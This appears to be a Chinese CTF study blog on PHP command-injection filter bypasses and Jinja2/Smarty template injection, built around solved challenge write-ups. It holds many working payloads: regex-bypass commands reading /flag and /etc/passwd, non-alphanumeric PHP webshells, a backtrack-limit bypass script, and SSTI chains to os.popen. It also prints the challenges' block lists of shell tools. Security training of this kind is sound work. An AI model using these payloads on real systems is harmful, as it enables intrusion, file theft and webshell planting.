                '/wget|dir|nl|nc|cat|tail|more|flag|sh|cut|awk|strings|od|curl|ping|\\*|sort|zip|mod|sl|find|sed|cp|mv|ty|php|tee|txt|grep|base|fd|df|\\\\|more|cc|tac|less|head|\.|\{|\}|uniq|copy|%|file|xxd|date|\[|\]|flag|bash|env|!|\?|ls|\'|\"|id/i',
                $cmd
            )) {
                echo "你传的参数似乎挺正经的,放你过去吧<br>";
                system($cmd);
            } else {
                echo "nonono,hacker!!!";
            }
        }
    }
}
```

这个Number简单，直接给个数组就绕过了，Number[]=a，重点是这个正则

没过滤$，直接参数拼接

```
Number[]=a&cmd=b=l;c=s;d=/;$b$c%20$d;

Number[]=a&cmd=b=bas;c=e64;a=s;c=h;echo%2Y2F0IGZsYWcudHh0|$b$c%20-d|$a$c
```

---

**[BUUCTF在线评测](https://buuoj.cn/challenges#EasyBypass) EasyByPass**

```php
<?php

highlight_file(__FILE__);

$comm1 = $_GET['comm1'];
$comm2 = $_GET['comm2'];

if(preg_match("/\'|\`|\\|\*|\n|\t|\xA0|\r|\{|\}|\(|\)|<|\&[^\d]|@|\||tail|bin|less|more|string|nl|pwd|cat|sh|flag|find|ls|grep|echo|w/is", $comm1))
    $comm1 = "";
if(preg_match("/\'|\"|;|,|\`|\*|\\|\n|\t|\r|\xA0|\{|\}|\(|\)|<|\&[^\d]|@|\||ls|\||tail|more|cat|string|bin|less||tac|sh|flag|find|grep|echo|w/is", $comm2))
    $comm2 = "";

$flag = "#flag in /flag";

$comm1 = '"' . $comm1 . '"';
$comm2 = '"' . $comm2 . '"';

$cmd = "file $comm1 $comm2";
system($cmd);
?>
```

发现对于comm1没有过滤`""` ，就可以尝试闭合左右两边的双引号，且虽然过滤了flag，却没有过滤 `?`

```
?comm1=index";tac /fla?;"&comm2=1
```

[BUUCTF在线评测](https://buuoj.cn/challenges#[红明谷CTF 2021]write_shell) **[红明谷CTF 2021]write_shell**

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
function check($input){
    if(preg_match("/'| |_|php|;|~|\\^|\\+|eval|{|}/i",$input)){
        // if(preg_match("/'| |_|=|php/",$input)){
        die('hacker!!!');
    }else{
        return $input;
    }
}

function waf($input){
  if(is_array($input)){
      foreach($input as $key=>$output){
          $input[$key] = waf($output);
      }
  }else{
      $input = check($input);
  }
}

$dir = 'sandbox/' . md5($_SERVER['REMOTE_ADDR']) . '/';
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
?>
```

php标签的`php`被过滤，可以换用短标签`<?= code?>`，`?>`对于一组PHP代码中最后一句起到替代`;`

**payload:**

```
?action=upload&data=<?echo%09`ls%09/`?>
```

因为题目中过滤了php，所以用php短标签来绕过`<?= ?>`等效于`<?echo ?>`

```php
$_SERVER['REMOTE_ADDR'];
```

输出访问者的IP地址

### 回溯限制

[NISACTF 2022]middlerce | NSSCTF](https://www.nssctf.cn/problem/1897)

**源码：**

```php
<?php
include "check.php";
if (isset($_REQUEST['letter'])){
    $txw4ever = $_REQUEST['letter'];
    if (preg_match('/^.*([\w]|\^|\*|\(|\~|\`|\?|\/| |\||\&|!|\<|\>|\{|\x09|\x0a|\[).*$/m',$txw4ever)){
        die("再加把油喔");
    }
    else{
        $command = json_decode($txw4ever,true)['cmd'];
        checkdata($command);
        @eval($command);
    }
}
else{
    highlight_file(__FILE__);
}
?>
```

- `.` 匹配**任意一个字符**（除换行符 `\n` 外，除非启用 `s` 模式）
- `*` 表示**前面的字符（或组）重复 0 次或多次**

这两个加起来就导致了 **.*** 将会一直匹配到最后字符串的最后，然后轮到下一个字符

PHP 为了防止正则表达式的拒绝服务攻击（reDOS），给 pcre 设定了一个回溯次数上限 pcre.backtrack_limit ： `1000000`

当回溯次数超过100万次时，preg_match返回的就是false，表示此次实行失败（超出限制）

所以我们可以通过发送超长字符串来使正则执行失败，绕过对php的限制

```python
import requests
url = 'http://node4.anna.nssctf.cn:28058/'
payload = '{"cmd":"?><?=`sort /f*`?>","+":"' + "-" * 1000000 + '"}'
res = requests.post(url=url, data={"letter": payload})
print(res.text)
```

### 无回显RCE

#### 利用http标头

[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]R!!C!!E!!) R!!C!!E!!

扫目录+`python GitHack.py URL`

看到源码：

```php
<?php
highlight_file(__FILE__);
if (';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['star'])) {
    if(!preg_match('/high|get_defined_vars|scandir|var_dump|read|file|php|curent|end/i',$_GET['star'])){
        eval($_GET['star']);
    }
}
```

这里可以用上文提到的scandir组合拳去做，但是发现没有什么效果，这里就可以用查看请求头的方法：

```
?star=print_r(getallheaders());
```

然后选择命令加在UA上

```
?star=eval(next(getallheaders()));
```

#### 只允许用特殊字符

[[安洵杯 2020]BASH | NSSCTF](https://www.nssctf.cn/problem/909)

**源码：**

```php
 <?php
highlight_file(__FILE__);
if(isset($_POST["cmd"]))
{
    $test = $_POST['cmd'];
    $white_list = str_split('${#}\\(<)\'0');
    $char_list = str_split($test);
    foreach($char_list as $c){
        if(!in_array($c,$white_list)){
                die("Cyzcc");
            }
        }
    exec($test);
}
?>
```

[BashFuck Payload Generator](https://probiusofficial.github.io/bashFuck/)

#### 写文件到其他地方

[BUUCTF在线评测](https://buuoj.cn/challenges#[NewStarCTF 2023 公开赛道]R!!!C!!!E!!!) R!!!C!!!E!!!

源码：

```php
<?php
highlight_file(__FILE__);
class minipop{
    public $code;
    public $qwejaskdjnlka;
    public function __toString()
    {
        if(!preg_match('/\\$|\.|\!|\@|\#|\%|\^|\&|\*|\?|\{|\}|\>|\<|nc|tee|wget|exec|bash|sh|netcat|grep|base64|rev|curl|wget|gcc|php|python|pingtouch|mv|mkdir|cp/i', $this->code)){
            exec($this->code);
        }
        return "alright";
    }
    public function __destruct()
    {
        echo $this->qwejaskdjnlka;
    }
}
if(isset($_POST['payload'])){
    //wanna try?
    unserialize($_POST['payload']);
}
```

```php
<?php

class minipop{
    public $code="ls / | t''ee b";
    public $qwejaskdjnlka;
}
$a=new minipop();
$b= new minipop(); //调用两次
$b->qwejaskdjnlka=$a;
echo serialize($b);

?>
```

然后直接访问b即可

也可以尝试下面这个方法：

[NewStarCTF 2023 公开赛道]R!!!C!!!E!!! | 北歌](https://kinsey973.github.io/2025/02/20/NewStarCTF-2023-公开赛道-R-C-E/)

由于使用了exec，程序不会有回显，但是没有过滤sed，我们可以把正则里的|删去

```php
$a = new minipop;
$a->qwejaskdjnlka = new minipop;
$a->qwejaskdjnlka->code = 'sed -i \'s/|//g\' index`echo -e "\x2ep"`hp';
$a->qwejaskdjnlka->code = 'ls / >1.php';
$a->qwejaskdjnlka->code = 'cat /flag_is_h3eeere >1.php';
echo (serialize($a));
```

**`echo -e "\x2ep"`**

- `\x2e` 是十六进制，代表字符 `.`
- `\x70` 是十六进制，代表字符 `p`
- 所以 `echo -e "\x2ep"` 输出就是 `.p`

```bash
index`echo -e "\x2ep"`hp
```

- 反引号会执行命令并替换结果
- 最终拼接成：`index.php`

**sed 命令**

```bash
sed -i 's/|//g' index.php
```

- `-i`：直接修改文件（不备份）
- `'s/|//g'`：把文件中所有的 `|` 字符**删除**

### 无参数RCE

[BUUCTF在线评测](https://buuoj.cn/challenges#[GXYCTF2019]禁止套娃) **禁止套娃**

跳过前面运用GitHack的部分，直接看RCE部分

源码：

```php
<?php
include "flag.php";
echo "flag在哪里呢？<br>";
if(isset($_GET['exp'])){
    if (!preg_match('/data:\/\/|filter:\/\/|php:\/\/|phar:\/\//i', $_GET['exp'])) {
        if(';' === preg_replace('/[a-z,_]+\((?R)?\)/', NULL, $_GET['exp'])) {
            if (!preg_match('/et|na|info|dec|bin|hex|oct|pi|log/i', $_GET['exp'])) {
                // echo $_GET['exp'];
                @eval($_GET['exp']);
            }
            else{
                die("还差一点哦！");
            }
        }
        else{
            die("再好好想想！");
        }
    }
    else{
        die("还想读flag，臭弟弟！");
    }
}
// highlight_file(__FILE__);
?>
```

**Padyload：**

用 **current(localeconv())** 来代替了 `.`

```php
?exp=readfile(next(array_reverse(scandir(current(localeconv())))));
```

### 不包含字母和数字

[一些不包含数字和字母的webshell | 离别歌](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum.html)

#### 异或

```php
<?php
$_=('%01'^'`').('%13'^'`').('%13'^'`').('%05'^'`').('%12'^'`').('%14'^'`');
// $_='assert';
$__='_'.('%0D'^']').('%2F'^'`').('%0E'^']').('%09'^']'); // $__='_POST';
$___=$$__;
$_($___[_]); // assert($_POST[_]);
```

URL编码的为不可见字符

#### 取反

```php
<?php
$_=[]; //
$__=$_.$_; //arrayarray
$_=($_==$__);//$_=(array==arrayarray)明显不相同 false 0
$__=($_==$_);//$__=(array==array) 相同返回1

$___ = ~区[$__].~冈[$__].~区[$__].~勺[$__].~皮[$__].~针[$__];//system
$____ = ~码[$__].~寸[$__].~小[$__].~欠[$__].~立[$__];//_POST

$____($$__[_]);//也就是system($_POST[_])
```

且`true+true==2`即`('>'>'<')+('>'>'<')==2`

#### 自增

```php
<?php
$_ = [].'_';
$__ = $_[1]; // r
$_ = $_[0];	// A
$_++;$_++; // C
$_0 = $_; // $_0 = C
$_++;$_++;$_++;$_++; // G
$__ = $_0.++$_.$__;
$_ = '_'.$__(71).$__(69).$__(84);
echo $_;
echo "</br>";
echo $_0;
echo "</br>";
echo $__;
// $$_[1]($$_[2]);
// $_GET[1]($_GET[2])
```

### 其他例题

[ctf.show](https://ctf.show/challenges#simple_php-4329) **CISCN 2024 simple_php**

```php
ini_set('open_basedir', '/var/www/html/');
error_reporting(0);

if(isset($_POST['cmd'])){
    $cmd = escapeshellcmd($_POST['cmd']);
     if (!preg_match('/ls|dir|nl|nc|cat|tail|more|flag|sh|cut|awk|strings|od|curl|ping|\*|sort|ch|zip|mod|sl|find|sed|cp|mv|ty|grep|fd|df|sudo|more|cc|tac|less|head|\.|{|}|tar|zip|gcc|uniq|vi|vim|file|xxd|base64|date|bash|env|\?|wget|\'|\"|id|whoami/i', $cmd)) {
         system($cmd);
}
}

show_source(__FILE__);
?>
```

可以用diff读目录，dd读文件：

```
diff / /home
```

会对根目录 `/` 和 `/home` 目录的内容进行比较。`diff --recursive` 会逐文件和目录地比较两路径的内容，输出差异信息

根目录没有flag，读passwd：

```
dd if=/etc/passwd
```

`dd` 会将输入数据复制到标准输出（`stdout`），如果没有指定输出文件（`of`），数据会直接显示在终端

/etc/passwd看到有mysql，弱密码登mysql得到flag：

```
cmd=mysqldump -uroot -proot --all-databases
```

## SSTI

```
因为hexo的关系，这里不在代码块外的{{}}统一换成{{...}}
```

### 介绍

模板引擎：（这里特指用于Web开发的模板引擎）

是为了使用户界面与业务数据（内容）分离而产生的，它可以生成特定格式的文档，利用模板引擎来生成前端的html代码，模板引擎会提供一套生成html代码的程序，然后只需要获取用户的数据，然后放到渲染函数里，然后生成模板+用户数据的前端html页面，然后反馈给浏览器，呈现在用户面前

**SSTI(Server-Side Template Injection)：服务器端模板注入**

漏洞成因就是服务端接收了用户的恶意输入以后，未经任何处理就将其作为 Web 应用模板内容的一部分，模板引擎在进行目标编译渲染的过程中，执行了用户插入的可以破坏模板的语句，因而可能导致了敏感信息泄露、代码执行、GetShell 等问题

### Smarty SSTI

[BUUCTF在线评测](https://buuoj.cn/challenges#[CISCN2019 华东南赛区]Web11)

Smarty的{if}条件判断和PHP的if 非常相似，只是增加了一些特性。每个{if}必须有一个配对的{/if}. 也可以使用{else} 和 {elseif}. 全部的PHP条件表达式和函数都可以在if内使用，如`*||*,or,&&,and,is_array(),`等等

既然全部的PHP条件表达式和函数都可以在if内使用,那我们在里面写php代码也行。
`{if phpinfo()}{/if}`

payload:

`X-Forwarded-For:{if system('cat /flag')}{/if}`

---

### 原理

[CTF web漏洞合集 Python篇（1）python中的SSTI - LamentXU - 博客园](https://www.cnblogs.com/LAMENTXU/articles/18442823)

[Python SSTI漏洞学习总结 - Tuzkizki - 博客园](https://www.cnblogs.com/tuzkizki/p/15394415.html)

[SSTI模板注入 | Antel0p3’s blog](https://antel0p3.github.io/2023/10/20/ssti/)

介于jinja2出现的非常多，就只看看jinja2

![](./images/09.webp)

先看这个包浆的图片（）

可以知道49如果回显是49（也就是执行了里面的命令）的话，就说明存在SSTI

然后可以再试NaN，如果还是49就可以下判断了，但是一般题目就是前一步可以直接下结论是jinja2内部存在的SSTI

**那么什么是jinja2？**

Jinja 模板只是一个文本文件，可以 基于模板生成任何基于文本的格式（HTML、XML、CSV、LaTeX 等），一般用在前端的项目中，渲染 HTML 文件

模板包含变量或表达式，这两者在模板求值的时候会被替换为值。模板中还有标签，控制模板的逻辑。模板语法的大量灵感来自于 Django 和 Python

基本语法：

```
语句 {% ... %}
变量 {{ ... }}
注释 {# ... #}
```

常用的语句包括：for、if、set、include、block、filter 等

变量通过传递字典来进行使用，当使用 for 语句的时候，变量可以是列表

创建和渲染模板的最基本方法是通过 `Template`，通过创建一个 `Template` 的实例，
会得到一个新的模板对象，模板对象有一个 `render()` 的方法，该方法在调用 `dict` 或 `keywords` 参数时填充模板

E.g

```python
from jinja2 import Template

eg = Template('hello {{name}}')
result = eg.render(name = '111')
print(result)
```

结果就是

`hello 111`

**成因：**

欸但是一般代码中不带这个`{{...}}`，就会出现：

```python
from flask import Flask, request, render_template_string
from jinja2 import Template
app = Flask(__name__)

@app.route('/')
def main():
    name = request.args.get('name')
    t = '''
        <html>
            <h1>Hello %s</h1>
        </html>
        ''' % (name)
    return render_template_string(t)
```

或者

```python
from flask import Flask, request, render_template_string
from jinja2 import Template
app = Flask(__name__)

@app.route('/')
def main():
    name = request.args.get('name')
    t = Template'''
        <html>
            <h1>Hello  %s</h1>
        </html>
        ''' % (name)
    return t.render()
```

再或者

```python
from jinja2 import Template

name = input("please input name:")  # 用于模拟获取 name 参数，你可以根据实际情况获取 name 的值
t = Template('''
    <html>
        <h1>Hello  %s</h1>
    </html>
    ''' % (name))
print(t.render())
```

这边你正常传入一个字符串，就是正常显示的，但是当你传入一个`{{7*7}}`，结果就是会变成49，这是因为`{{...}}`被渲染到Template里了，这点在上面的jinja2语法中有所体现

![](./images/10.webp)

然后传入49

![](./images/11.webp)

那么我们知道了可以传入`{{...}}`进而被Template渲染后，我们就可以尝试干两件事：**获取信息**和**RCE**

我们先看获取一些信息这边

比如查看一些什么config和env

```
{{config}}		# 获取config，包含flag
{{request.environ}}	# 获取环境信息
```

给个源码方便你们也可以试试（）

```python
from jinja2 import Template
from flask import Flask,request,render_template_string
import os
app = Flask(__name__)

app.config['Flag'] = 'flag{You_Find_Me!!!}'

FLAG = os.getenv('FLAG', 'flag{here_is_a_flag!!!}')

@app.before_request
def add_flag_to_environ():
    request.environ['FLAG'] = FLAG

@app.route('/')
def main():
    name = request.args.get('name','ok')
    t = '''
        <html>
            <h1>Hello %s</h1>
        </html>
        ''' % (name)
    return render_template_string(t)

if __name__ == '__main__':
    app.run(host='0.0.0.0',port = 5000)
```

然后我们直接 `?name={{config}}`

可以看到

![](./images/12.webp)

再看看 `{{request.environ}}`

![](https://marblue.pink/2025/05/31/Web%E5%9F%BA%E7%A1%80-1/w5.png)

如果是想进行RCE的话，那就需要os库，但是肯定不会傻到内置os库给你用的，所以就需要你自己导入一个os库，使用system或者popen这种危险函数来读取

然后就有思路：

- 使用万能的对象（比如字符串对象’’）-> 子类 -> 基类 -> 危险类的危险函数（大多数情况）
- 直接使用代码中定义的对象（包括已经导入的库）所包含的危险子类中的危险函数（[R3CTF 2024 web jinjaclub wp - LamentXU - 博客园](https://www.cnblogs.com/LAMENTXU/articles/18243707)）

这里说是“万能的对象”，其实大多数情况下，最好用最经典的还是字符串对象’’，当然[]这些对象也是可以的

python中每个对象都有个属性`__class__`，用于返回该对象所属的类。而我们要做的，就是**获取到object基类**

**使用`''.__class__`我们就完成了第一步，即，获取到一个字符串对象**

`[]`和`{}`也可以

![](./images/13.webp)

还有：

`__bases__`：以元组的形式返回一个类所直接继承的类

`__base__`：以字符串形式返回一个类所直接继承的类

`__mro__`：返回解析方法调用的顺序

`__subclasses__()`： 是一个特殊方法，用于获取某个类的所有直接子类

`__init__`：所有自带带类都包含init方法，便于利用他当跳板来调用globals

`function.__globals__`：用于获取function所处空间下可使用的module、方法以及所有变量

`['__builtins__']`：从全局变量字典中获取内置模块的引用

- 通过 `__builtins__` 访问 `eval()` 或 `exec()` 函数来执行恶意代码
- 使用 `__builtins__` 中的 `open()` 函数来读取或写入文件
- 利用 `__builtins__` 中的 `__import__()` 函数来动态导入其他模块，比如 `os` 或 `sys`，然后执行系统命令

`__import__`：导入模块

`__getitem__`：提取元素

比如：

```python
print("".__class__.__bases__)

#(<class 'object'>,)
```

1. `""`：创建一个空字符串
2. `__class__`：访问该空字符串的类。对于字符串对象，其类是 `str`
3. `__bases__`：访问 `str` 类的基类。对于内置类型，`str` 类的基类是 `object`

这三个属于获取基类的办法。获取到object基类之后，因为这个基类的子类是这个python程序目前的所有类，所以可以直接找到我们要的os（是基类的一个子类）

**使用`"".__class__.__bases__`或`"".__class__.__mro__[1]`或`"".__class__.__base__`我们就完成了第二步，即，获取到了object基类**

我们看这个：

```python
print("".__class__.__mro__[1].__subclasses__())
```

1. 获取空字符串的类：`"".__class__` 返回 `str` 类
2. 获取 `str` 类的继承顺序：`__mro__` 返回一个元组，列出 `str` 类及其基类的顺序
3. 获取 `str` 类的直接基类：`[1]` 取出 `__mro__` 元组中的第二个元素，即 `object` 类
4. 获取 `object` 类的所有直接子类：调用 `__subclasses__()` 方法

这样打印出来的结果就是object下的所有子类

现在我们要进行RCE的话

我们要做的，是找到使用os的内置类。那这可多了，这里可以fuzz出（由python环境改变而改变，可以直接bp数字爆破一下）如果没有的话，也可以找一些可以读取文件的内置类，那么 **warnings.catch_warnings** 类 可就成重灾区了（有很多其他的）

我们发现object基类的`__subclasses__()`中  的索引值为138（随环境改变而改变），导入他后直接导入os并RCE即可，你去找`os._wrap_close`也可以

```
{{''.__class__.__bases__[0].__subclasses__()[137].__init__.__globals__['__builtins__']['eval']('__import__("os").popen("tac flag").read()')}}
```

也可以稍微拼接绕过一下

```
{{[].__class__.__base__.__subclasses__()[138].__init__['__glo'+'bals__']['__builtins__']['eval']("__import__('os').popen('ls').read()")}}
```

当然，你也可以找到其他调用了os的内置类，利用 `__init__` 和 `function.__globals__` 来调用内置类中os类的方法，如subprocess.popen：

```
{{"".__class__.__mro__[1].__subclasses__()[300].__init__.__globals__["os"]["popen"]("whoami").read()}}
```

有用的python内置类有很多，这里贴一个脚本，可以直接把subclass出来的东西放data里帮你检测有用的类的索引

```python
import re

# 将查找到的父类列表替换到data中 ''.__class__.__mro__[-1].__subclasses__()
data = r'''
    [<class 'type'>, <class 'weakref'>, ......]
'''
# 在这里添加可以利用的类，下面会介绍这些类的利用方法
userful_class = ['linecache', 'os._wrap_close', 'subprocess.Popen', 'warnings.catch_warnings', '_frozen_importlib._ModuleLock', '_frozen_importlib._DummyModuleLock', '_frozen_importlib._ModuleLockManager', '_frozen_importlib.ModuleSpec']

pattern = re.compile(r"'(.*?)'")
class_list = re.findall(pattern, data)
for c in class_list:
    for i in userful_class:
        if i in c:
            print(str(class_list.index(c)) + ": " + c)
```

做题流程也很明确了：确定好要用SSTI打RCE之后用burp（payload：`"".__class__.__mro__[1].__subclasses__()`）fuzz服务器找os或者file，然后读取文件或RCE

**总结一下就是：先找object基类，然后subclasses出所有的类（就应该是一大坨玩意）然后放上面那个脚本里跑索引。找到能用的类之后去网上找这个类对应的payload打就完了）**

### Bypass

#### 过滤了两个大括号

可以直接`{%print()%}`替代，上文有介绍，与`{{...}}`同等效果，想看回显可以

```
{%print(7*7)%}
```

也可以使用flask控制语句`{%...%}`以`{%end%}`结尾(括号内可控制语句,定义变量,写循环判断)

于是使用

```
{%if().__class__%}123{%endif%}
```

如果`__class__`类下存在内容就输出123

你甚至可以用循环来查找可以用的类

```
{% for c in. class.base_subclasses () %}{% if c.__name__=='catch warnings'%}{{c.__init__.__globals__['__builtins__'] .eval('__import__("os").popen("<command>").read()')}}{% endif%}{% endfor %}

% 是模板引擎（如 Jinja2）中的一个特殊字符，用于标记模板代码的开始和结束
{% for c in class.base_subclasses() %}：这是一个循环语句，它遍历class的所有基类（父类）的子类
{% if c.__name__=='catch warnings'%}：这是一个条件判断语句，它检查当前遍历到的子类的名称是否是'catch warnings'
c.__init__.__globals__：获取当前类__init__方法的全局变量字典
['__builtins__']：从全局变量字典中获取内置模块的引用
eval('__import__("os").popen("<command>").read()')：使用eval函数执行一个字符串形式的Python表达式。这个表达式首先导入os模块，然后使用popen函数执行一个系统命令（<command>应被替换为实际的命令），并读取命令的输出结果
{% endif %}：结束条件判断语句
{% endfor %}：结束循环语句
```

#### 字符串拼接

```
"__glo"+"bal__" == "__global__"
```

#### 过滤了 .

`[]`替代

```python
a.b == a['b']
```

### request.args逃逸

如果题目中没有过滤request，则可以将一些含有敏感字符的位置用get传，再在SSTI中用request.args.arg1逃逸到get参数里去

```go
request.args.name
request.cookies.name
request.headers.name
request.values.name
request.form.name
```

**GET** (用**request.args**)

```python
{{().__class__.__bases__[0].__subclasses__()[213].__init__.__globals__.__builtins__[request.args.arg1](request.args.arg2).read()}}&arg1=open&arg2=/etc/passwd
```

**POST** (用**request.values**)

```python
{{().__class__.__bases__[0].__subclasses__()[40].__init__.__globals__.__builtins__[request.values.arg1](request.values.arg2).read()}}
post:arg1=open&arg2=/etc/passwd
```

#### 过滤了 []

**.getitem**

```cpp
tuple[0] == tuple.getitem(0)
```

**.pop**

```
__subclasses__()[128] = __subclasses__().pop(128)
```

E.g

```python
# 原payload，可以使用__base__绕过__bases__[0]
"".__class__.__bases__[0].__subclasses__()[128].__init__.__globals__.popen('whoami').read()
# 通过__getitem__()绕过__bases__[0]、通过pop(128)绕过__subclasses__()[128]
"".__class__.__bases__.__getitem__(0).__subclasses__().pop(128).__init__.__globals__.popen('whoami').read()

# 原payload
[].__class__.__bases__[0].__subclasses__()[59].__init__.__globals__['__builtins__']['eval']("__import__('os').popen('whoami').read()")
# 绕过
[].__class__.__base__.__subclasses__().__getitem__(59).__init__.__globals__.__builtins__.eval("__import__('os').popen('whoami').read()")
```

`pop` 是列表的一个方法，用于移除列表中的元素并返回该元素。这里 `pop(128)` 表示从列表中移除并返回索引为 128 的元素

#### 过滤了 config

```python
# 绕过，同样可以获取到config
{{self.dict._TemplateReference__context.config}}
```

用内置函数

```python
{{url_for.__globals__['current_app'].config}}
```

#### 过滤了`__init__`

用`__enter__`或者`__exit__`替代

```
{{().__class__.__bases__[0].__subclasses__()[213].__enter__.__globals__['__builtins__']['open']('/etc/passwd').read()}}

{{().__class__.__bases__[0].__subclasses__()[213].__exit__.__globals__['__builtins__']['open']('/etc/passwd').read()}}
```

#### 过滤了os

可以使用翻转字符的方法，比如

```python
__import__('so'[::-1]).popen
```

这跟`__import__('os').popen`等效

#### 编码过滤

```python
# 以下皆为 ""["__class__"] 等效形式
# 八进制
""["\137\137\143\154\141\163\163\137\137"]
# 十六进制
""["\x5f\x5f\x63\x6c\x61\x73\x73\x5f\x5f"]
# Unicode
""["\u005f\u005f\u0063\u006c\u0061\u0073\u0073\u005f\u005f"]
```

实战下就可以是：

```python
{%print(lipsum|attr("\u005f\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u0073\u005f\u005f")|attr("\u005f\u005f\u0067\u0065\u0074\u0069\u0074\u0065\u006d\u005f\u005f")("so"[::-1])|attr("popen")("\u0063\u0061\u0074\u0020\u002f\u0066\u006c\u0061\u0067")|attr("read")())%}

#{%print(lipsum|attr("__globals__")|attr("__getitem__")("os")|attr("popen")("cat /flag")|attr("read")())%}
```

### 一些高端的∞

展示些高端玩法（）

#### 内置类 Undefined

在渲染`().__class__.__base__.__subclasses__().c.__init__`初始化一个类时，此处由于不存在c类理论上应该报错停止执行，但是实际上并不会停止执行，这是由于Jinja2内置了**Undefined**类型，渲染结果显示为`<class 'jinja2.runtime.Undefined'>`，所以看起来并不存在的c类实际上触发了内置的**Undefined**类型

可用payload：

```python
a.__init__.__globals__.__builtins__.open("C:\Windows\win.ini").read()

a.__init__.__globals__.__builtins__.eval("__import__('os').popen('whoami').read()")

{%print(g.pop.__globals__.__builtins__.__import__('so'[::-1]).popen('tac /*').read())%}
```

#### 过滤器

[Template Designer 文档 — Jinja 文档 （3.2.x）](https://jinja.palletsprojects.com/en/latest/templates/#filters)

在 Jinja2 中，过滤器（Filters）用于对变量进行转换或格式化。过滤器可以用来修改变量的值，使其符合特定的格式或需求。过滤器在模板中使用管道符号 `|` 进行应用，可以链式调用多个过滤器

假设我们有以下模板变量：

```python
from datetime import datetime

context = {
    'name': 'miHoYo',
    'items': ['zzz', 'starrailway', 'genshin'],
    'price': 42.5,
    'now': datetime.now()
}
```

**常用过滤器**

1. **`default`**：为变量提供默认值

   ```
   {{ undefined_variable|default("No value") }}  {# 输出：No value #}
   ```
2. **`length`**：获取列表或字符串的长度

   ```
   {{ items|length }}  {# 输出：3 #}
   ```
3. **`lower`**、**`upper`**、**`title`**：转换字符串的大小写

   ```
   {{ name|lower }}  {# 输出：mihoyo #}
   {{ name|upper }}  {# 输出：MIHOYO #}
   {{ name|title }}  {# 输出：miHoYo #}
   ```
4. **`join`**：将列表元素连接成字符串

   ```
   {{ items|join(", ") }}  {# 输出：zzz, starrailway, genshin #}
   ```
5. **`replace`**：替换字符串中的子串

   ```
   {{ "Hello World"|replace("World", "Jinja2") }}  {# 输出：Hello Jinja2 #}
   ```
6. **`format`**：格式化字符串

   ```
   {{ "Price: %.2f"|format(price) }}  {# 输出：Price: 42.50 #}
   ```
7. **`select`**、**`reject`**：选择或排除列表中的元素

   ```
   {{ items|select("startswith", "z")|list }}  {# 输出：['zzz'] #}
   {{ items|reject("endswith", "z")|list }}  {# 输出：['starrailway', 'genshin'] #}
   ```
8. **`date`**：格式化日期

   ```
   {{ now|date("%Y-%m-%d %H:%M:%S") }}  {# 输出：当前日期和时间 #}
   ```

**多个过滤器链式调用**

```
{{ items|length|default(0) }}  {# 如果 items 是 None 或空的，输出 0 #}
```

这里我们着重看看 **set** 和 **attr()**

---

##### set

`set` 过滤器在 Jinja2 中用于定义和赋值变量

先来看

```
{% set one = dict(c=a) | join | count %}
```

**`dict(c=a)`**

- **作用**：创建一个字典，键是字符串 `"c"`，值是变量 `a`
- **示例**：如果 `a` 的值是 `"test"`，那么 `dict(c=a)` 的结果是 `{"c": "test"}`

那我们可以用这个构造：

```python
{% set a = dict(po=a,p=a)|join %}  {# 构造 'pop' #}
{% set b = ( ()|select|string|list )|attr(a)(24) %}  {# 构造 '_' #}
```

当然你要是构造不出 `_` 可以直接入手找 `_`

```python
{%set one=dict(c=a)|join|count%}
{%set two=dict(cc=a)|join|count%}
{%set three=dict(ccc=a)|join|count%}
{%set four=dict(cccc=a)|join|count%}
{%set five=dict(ccccc=a)|join|count%}
{%set six=dict(cccccc=a)|join|count%}
{%set seven=dict(ccccccc=a)|join|count%}
{%set eight=dict(cccccccc=a)|join|count%}
{%set nine=dict(ccccccccc=a)|join|count%}
{%set pop=dict(pop=a)|join%}
{%set xxx=(lipsum|string|list)%}{%print xxx%}
```

数数看看`_`在第几个，然后拼接

```python
拼接数字为24

{%set one=dict(c=a)|join|count%}
{%set two=dict(cc=a)|join|count%}
{%set three=dict(ccc=a)|join|count%}
{%set four=dict(cccc=a)|join|count%}
{%set five=dict(ccccc=a)|join|count%}
{%set six=dict(cccccc=a)|join|count%}
{%set seven=dict(ccccccc=a)|join|count%}
{%set eight=dict(cccccccc=a)|join|count%}
{%set nine=dict(ccccccccc=a)|join|count%}
{%set pop=dict(pop=a)|join%}
{%set xxx=(lipsum|string|list)|attr(pop)(three*eight)%}{%print xxx%}
```

其余情况可以构造一个链：

```
{% set a = dict(po=a,p=a)|join %}  {# 构造 'pop' #}
{% set b = dict(glo=a, bals=a)|join %}  {# 构造 'globals' #}
{% set c = dict(geti=a, tem=a)|join %}  {# 构造 'getitem' #}
{% set d = dict(po=a, pen=a)|join %}  {# 构造 'popen' #}
{% set e = dict(rea=a, d=a)|join %}  {# 构造 'read' #}

{{ lipsum|attr(b)|attr(c)(dict(o=a,s=a)|join)|attr(d)(dict(l=a,s=a)|join)|attr(e)() }}
```

`lipsum.__globals__['os'].popen('ls').read()`

---

##### attr()

当某些字符如点号 (`.`)、中括号 (`[]`) 或引号被过滤时

```python
{{ ''|attr('__class__') }}  # 相当于 {{ ''.__class__ }}
```

链式调用

```python
{{ ''|attr('__class__')|attr('__base__')|attr('__subclasses__')()|attr('__getitem__')(77) }}

#{{''__class__.__base__.__subclasses__()[77]}}
```

---

#### lipsum

`lipsum` 是一个全局的函数或变量，它通常用于生成随机文本，但在 SSTI 攻击中，它也可以被用来获取内置模块或函数

`ipsum.__globals__` 是一个字典，包含了在 `lipsum` 函数定义时的全局变量。在 Jinja2 模板中，如果 `lipsum` 存在，攻击者可以利用它来访问全局变量，如 `__builtins__`、`os` 等模块

比如：

```
{{ lipsum.__globals__['os'].popen('ls').read() }}
```

使用 `popen` 方法执行命令 `ls`，并调用 `read()` 方法读取输出

```
{{ lipsum.__globals__.__builtins__.__import__('os').popen('ls').read() }}
```

通过 `__import__` 函数导入 `os` 模块，进而执行命令

那么结合一下前面的内容可以字符串拼接绕过

```python
{%print(lipsum['__glo'+'bals__']['__bui'+'ltins__']['__imp'+'ort__']('so'[::-1])['po'+'pen']('ls').read())%}
```

或者使用`attr`过滤器访问：

```python
